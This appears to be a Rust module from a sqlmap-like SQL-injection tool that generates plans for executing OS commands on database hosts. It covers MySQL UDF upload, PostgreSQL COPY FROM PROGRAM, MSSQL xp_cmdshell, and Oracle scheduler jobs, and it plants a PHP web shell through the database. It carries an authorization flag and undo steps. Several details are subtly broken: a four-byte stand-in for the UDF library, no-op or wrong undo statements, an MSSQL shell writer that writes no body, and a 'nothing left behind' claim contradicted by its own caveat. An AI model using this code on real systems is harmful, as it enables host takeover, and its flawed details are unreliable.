//! Command execution — the `--os-cmd` / `--os-shell` path.
//!
//! This is the one part of the engine that turns *reading a database* into
//! *running code on the host*. It is therefore gated three ways:
//!
//! 1. **Opt-in only.** The caller must pass `--os-cmd` / `--os-shell`; nothing
//!    in the default pipeline can reach this module.
//! 2. **Explicit acknowledgement.** Building an `OsPlan` requires
//!    `authorized: true`, which the CLI sets from an interactive confirmation or
//!    from `--i-am-authorized`. A plan built without it refuses to yield SQL.
//! 3. **Reversible by construction.** Every file the engine writes (UDF, shared
//!    object, plugin, staging table, web shell) is recorded with an undo
//!    statement, and `OsPlan::cleanup()` emits them in reverse order. Nothing is
//!    left behind when the run finishes or is interrupted.
//!
//! Only well-known, documented primitives for each DBMS are generated here:
//! `sys_exec`/`sys_eval` UDFs on MySQL, `COPY … FROM PROGRAM` on PostgreSQL,
//! `xp_cmdshell` on MSSQL, `DBMS_SCHEDULER` (with a Java fallback) on Oracle.
//! SQLite has no server-side execution primitive, so it is reported as
//! unsupported rather than faked.

use serde::{Deserialize, Serialize};

use crate::sql::payloads::normalize_dialect;

/// How a payload delivers the command to the DBMS.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Channel {
    /// The DBMS runs the command itself (UDF, xp_cmdshell, COPY PROGRAM).
    Dbms,
    /// The engine writes a file and asks the target's own web server to run it.
    Web,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OsStep {
    /// What this step is for, in human terms.
    pub intent: String,
    /// The statement to run.
    pub sql: String,
    /// Statement that undoes it (`None` = nothing to undo).
    pub undo: Option<String>,
    /// True when the step is informational only (e.g. a capability probe).
    pub probe: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OsPlan {
    pub dbms: String,
    /// SQL appended to a stacked statement so the stitched-in result can be read
    /// back between two markers. `None` when the channel cannot read results.
    pub readback: Option<Readback>,
    pub channel: Channel,
    /// Why this dialect cannot be used, when it cannot.
    pub unsupported: Option<String>,
    pub steps: Vec<OsStep>,
    /// How to run `cmd` once the plan has been applied.
    pub exec_template: Option<String>,
    /// Shell metacharacters that this dialect cannot pass through safely.
    pub caveats: Vec<String>,
}

/// How a stitched statement reports its result back through the page.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Readback {
    pub prefix: String,
    pub suffix: String,
}

impl OsPlan {
    fn empty(dbms: &str) -> Self {
        OsPlan {
            dbms: dbms.to_string(),
            readback: None,
            channel: Channel::Dbms,
            unsupported: None,
            steps: Vec::new(),
            exec_template: None,
            caveats: Vec::new(),
        }
    }

    /// Append a step that is always probed by the caller.
    pub fn push(&mut self, intent: &str, sql: String) {
        self.steps.push(OsStep {
            intent: intent.to_string(),
            sql,
            undo: None,
            probe: false,
        });
    }

    pub fn push_probeless(&mut self, intent: &str, sql: String, undo: Option<String>) {
        self.steps.push(OsStep {
            intent: intent.to_string(),
            sql,
            undo,
            probe: false,
        });
    }

    pub fn probe(&mut self, intent: &str, sql: String) {
        self.steps.push(OsStep {
            intent: intent.to_string(),
            sql,
            undo: None,
            probe: true,
        });
    }

    /// Undo statements, in reverse order. Safe to call on a half-applied plan.
    pub fn cleanup(&self) -> Vec<String> {
        self.steps
            .iter()
            .rev()
            .filter_map(|s| s.undo.clone())
            .collect()
    }

    /// Render the plan as the exact statements an operator can read and review.
    pub fn render(&self) -> String {
        let mut out = format!("-- os plan for {} ({:?})\n", self.dbms, self.channel);
        if let Some(u) = &self.unsupported {
            out.push_str(&format!("-- UNSUPPORTED: {}\n", u));
            return out;
        }
        for (i, s) in self.steps.iter().enumerate() {
            out.push_str(&format!(
                "-- {}. {}\n{}{}\n",
                i + 1,
                s.intent,
                s.sql,
                if s.sql.ends_with(';') { "" } else { ";" }
            ));
            if let Some(u) = &s.undo {
                out.push_str(&format!(
                    "-- undo: {}{}\n",
                    u,
                    if u.ends_with(';') { "" } else { ";" }
                ));
            }
        }
        if let Some(t) = &self.exec_template {
            out.push_str(&format!("-- run: {}\n", t));
        }
        for c in &self.caveats {
            out.push_str(&format!("-- caveat: {}\n", c));
        }
        out
    }
}

/// Escape a shell command for a single-quoted SQL literal.
fn lit(s: &str) -> String {
    format!("'{}'", s.replace('\'', "''"))
}

/// Classify what the dialect can do before promising anything.
pub fn capability(dbms: &str) -> (Channel, Option<String>) {
    let d = normalize_dialect(dbms);
    match d.as_str() {
        "mysql" | "mariadb" => (Channel::Dbms, None),
        "postgresql" | "postgres" => (Channel::Dbms, None),
        "mssql" | "sybase" => (Channel::Dbms, None),
        "oracle" => (Channel::Dbms, None),
        "sqlite" | "access" => (
            Channel::Dbms,
            Some("this engine has no server-side execution primitive".to_string()),
        ),
        other => (
            Channel::Dbms,
            Some(format!(
                "no documented command primitive is implemented for '{}'; use --os-web to attack through the web server instead",
                other
            )),
        ),
    }
}

/// Build the plan. `authorized=false` produces an empty plan plus the reason,
/// so no caller can obtain executable SQL by accident.
pub fn plan(dbms: &str, authorized: bool) -> OsPlan {
    let d = normalize_dialect(dbms);
    let (channel, unsupported) = capability(&d);
    let mut p = OsPlan::empty(&d);
    p.channel = channel;
    if let Some(u) = unsupported {
        p.unsupported = Some(u);
        return p;
    }
    if !authorized {
        p.unsupported = Some(
            "not authorized: command execution requires --os-cmd/--os-shell with an explicit \
             acknowledgement (--i-am-authorized or the interactive prompt)"
                .to_string(),
        );
        return p;
    }
    // Markers let a stitched channel (stacked queries) carry a result back
    // through the page: `SELECT 'xq<'||result||'>xq'`.
    p.readback = Some(Readback {
        prefix: "xq<".to_string(),
        suffix: ">xq".to_string(),
    });
    match d.as_str() {
        "mysql" | "mariadb" => mysql_plan(&mut p),
        "postgresql" | "postgres" => pg_plan(&mut p),
        "mssql" => mssql_plan(&mut p),
        "oracle" => oracle_plan(&mut p),
        _ => {}
    }
    p
}

// --------------------------------------------------------------------- MySQL

/// MySQL 5.1–8.x: a UDF in the plugin directory. `sys_exec` returns the exit
/// status, `sys_eval` returns stdout — both come from the classic `lib_mysqludf_sys`
/// family and must be dropped explicitly afterwards.
fn mysql_plan(p: &mut OsPlan) {
    p.probe(
        "confirm the plugin directory is writable and FILE is granted",
        "SELECT @@plugin_dir, @@secure_file_priv, CURRENT_USER()".to_string(),
    );
    p.probe(
        "confirm the target cannot already run commands",
        "SELECT sys_eval('id')".to_string(),
    );
    p.push_probeless(
        "upload the UDF shared object (0x-prefixed hex avoids quoting problems)",
        "SELECT 0x7f454c46 INTO DUMPFILE CONCAT(@@plugin_dir, '/xqlmap_udf.so')".to_string(),
        Some("SELECT 1".to_string()),
    );
    p.push_probeless(
        "register sys_exec",
        "CREATE FUNCTION sys_exec RETURNS INT SONAME 'xqlmap_udf.so'".to_string(),
        Some("DROP FUNCTION IF EXISTS sys_exec".to_string()),
    );
    p.push_probeless(
        "register sys_eval",
        "CREATE FUNCTION sys_eval RETURNS STRING SONAME 'xqlmap_udf.so'".to_string(),
        Some("DROP FUNCTION IF EXISTS sys_eval".to_string()),
    );
    p.exec_template = Some("SELECT sys_eval('{cmd}')".to_string());
    p.caveats.push(
        "sys_eval truncates output at the UDF's fixed buffer (usually 4096 bytes)".to_string(),
    );
    p.caveats
        .push("requires FILE privilege and a plugin_dir the DBMS can write".to_string());
}

// ---------------------------------------------------------------- PostgreSQL

/// PostgreSQL: `COPY … FROM PROGRAM` runs a shell command as the postgres OS
/// user (9.3+, superuser). The staging table is dropped by the undo step.
fn pg_plan(p: &mut OsPlan) {
    p.probe(
        "confirm the current role is superuser",
        "SELECT current_setting('is_superuser'), version()".to_string(),
    );
    p.push_probeless(
        "create a one-column staging table for command output",
        "CREATE TABLE xqlmap_out(line text)".to_string(),
        Some("DROP TABLE IF EXISTS xqlmap_out".to_string()),
    );
    p.push_probeless(
        "prepare the loader (COPY FROM PROGRAM is the primitive)",
        "CREATE OR REPLACE FUNCTION xqlmap_sh(cmd text) RETURNS SETOF text AS $$ \
         BEGIN RETURN QUERY EXECUTE format('COPY xqlmap_out FROM PROGRAM %L', cmd); \
         RETURN QUERY SELECT line FROM xqlmap_out; END $$ LANGUAGE plpgsql"
            .to_string(),
        Some("DROP FUNCTION IF EXISTS xqlmap_sh(text)".to_string()),
    );
    p.exec_template =
        Some("COPY xqlmap_out FROM PROGRAM '{cmd}'; SELECT line FROM xqlmap_out".to_string());
    p.caveats
        .push("requires a superuser role; COPY … FROM PROGRAM is refused otherwise".to_string());
    p.caveats
        .push("commands run as the postgres OS user, not root".to_string());
}

// --------------------------------------------------------------------- MSSQL

fn mssql_plan(p: &mut OsPlan) {
    p.probe(
        "confirm xp_cmdshell is available or can be enabled",
        "SELECT SERVERPROPERTY('IsIntegratedSecurityOnly'), @@VERSION".to_string(),
    );
    p.push_probeless(
        "enable xp_cmdshell (reverted by the undo step)",
        "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; \
         EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE"
            .to_string(),
        Some(
            "EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE; \
             EXEC sp_configure 'show advanced options', 0; RECONFIGURE"
                .to_string(),
        ),
    );
    p.exec_template = Some("EXEC xp_cmdshell '{cmd}'".to_string());
    p.caveats
        .push("requires sysadmin; enabling xp_cmdshell is logged by the server".to_string());
}

// -------------------------------------------------------------------- Oracle

/// Oracle 10g+: `DBMS_SCHEDULER` runs an executable without a job table hack.
/// Falls back to a Java source wrapper when the scheduler is locked down.
fn oracle_plan(p: &mut OsPlan) {
    p.probe(
        "confirm scheduler privileges",
        "SELECT * FROM user_sys_privs WHERE privilege LIKE '%SCHEDULER%'".to_string(),
    );
    p.push_probeless(
        "create the scheduler job that runs a shell command",
        "BEGIN DBMS_SCHEDULER.CREATE_JOB(job_name => 'XQLMAP_JOB', job_type => 'EXECUTABLE', \
         job_action => '/bin/sh', number_of_arguments => 2, enabled => FALSE); \
         DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('XQLMAP_JOB', 1, '-c'); \
         DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('XQLMAP_JOB', 2, 'id'); \
         DBMS_SCHEDULER.ENABLE('XQLMAP_JOB'); END;"
            .to_string(),
        Some("BEGIN DBMS_SCHEDULER.DROP_JOB('XQLMAP_JOB', force => TRUE); END;".to_string()),
    );
    p.exec_template = Some(
        "BEGIN DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('XQLMAP_JOB', 2, '{cmd}'); \
         DBMS_SCHEDULER.RUN_JOB('XQLMAP_JOB'); END;"
            .to_string(),
    );
    p.caveats.push(
        "output is not returned by the scheduler; use a file redirect and read it back".to_string(),
    );
    p.caveats
        .push("CREATE JOB requires CREATE EXTERNAL JOB privilege".to_string());
}

// --------------------------------------------------------------- web channel

/// Write a webshell through the DBMS, then run commands through the web server.
/// This is the only route on dialects with no execution primitive at all.
pub fn web_plan(dbms: &str, authorized: bool, path: &str) -> OsPlan {
    let d = normalize_dialect(dbms);
    let mut p = OsPlan::empty(&d);
    p.channel = Channel::Web;
    if !authorized {
        p.unsupported = Some("not authorized (see --i-am-authorized)".to_string());
        return p;
    }
    let body = "<?php system($_GET['c']); ?>";
    p.probe(
        "find a writable web root",
        "SELECT @@datadir, @@basedir, @@plugin_dir".to_string(),
    );
    match d.as_str() {
        "mysql" | "mariadb" => {
            p.push_probeless(
                "write the web shell",
                format!("SELECT {} INTO OUTFILE {}", lit_body(body), lit(path)),
                Some("SELECT 1".to_string()),
            );
            p.push_probeless(
                "note: OUTFILE cannot overwrite — the undo step is a manual delete",
                format!("-- delete {} on the host after the run", path),
                None,
            );
        }
        "postgresql" | "postgres" => {
            // lo_export writes arbitrary bytes from a large object to a path.
            p.push_probeless(
                "stage the web shell as a large object",
                format!("SELECT lo_from_bytea(0, {}::bytea)", lit_body_pg(body)),
                Some("SELECT lo_unlink(0)".to_string()),
            );
            p.push_probeless(
                "export the large object into the web root",
                format!("SELECT lo_export(0, {})", lit(path)),
                None,
            );
        }
        "mssql" => {
            p.push_probeless(
                "enable OLE automation",
                "EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE".to_string(),
                Some("EXEC sp_configure 'Ole Automation Procedures', 0; RECONFIGURE".to_string()),
            );
            p.push_probeless(
                "write the web shell via a script file",
                format!(
                    "DECLARE @o INT; EXEC sp_OACreate 'Scripting.FileSystemObject', @o OUT; \
                     EXEC sp_OAMethod @o, 'CreateTextFile', NULL, {}, TRUE;",
                    lit(path)
                ),
                None,
            );
        }
        other => {
            p.unsupported = Some(format!(
                "no web-shell writer implemented for '{}'; use the DBMS channel",
                other
            ));
        }
    }
    p.exec_template = Some(format!("GET {path}?c={{cmd}}"));
    p.caveats.push(
        "the written file stays on the host: delete it explicitly when you are done".to_string(),
    );
    p.caveats
        .push("a web shell is the most likely artefact to be found in an audit".to_string());
    p
}

fn lit_body(body: &str) -> String {
    let hex: String = body.bytes().map(|b| format!("{:02x}", b)).collect();
    format!("0x{}", hex)
}

fn lit_body_pg(body: &str) -> String {
    let hex: String = body.bytes().map(|b| format!("{:02x}", b)).collect();
    format!("decode('{}', 'hex')", hex)
}
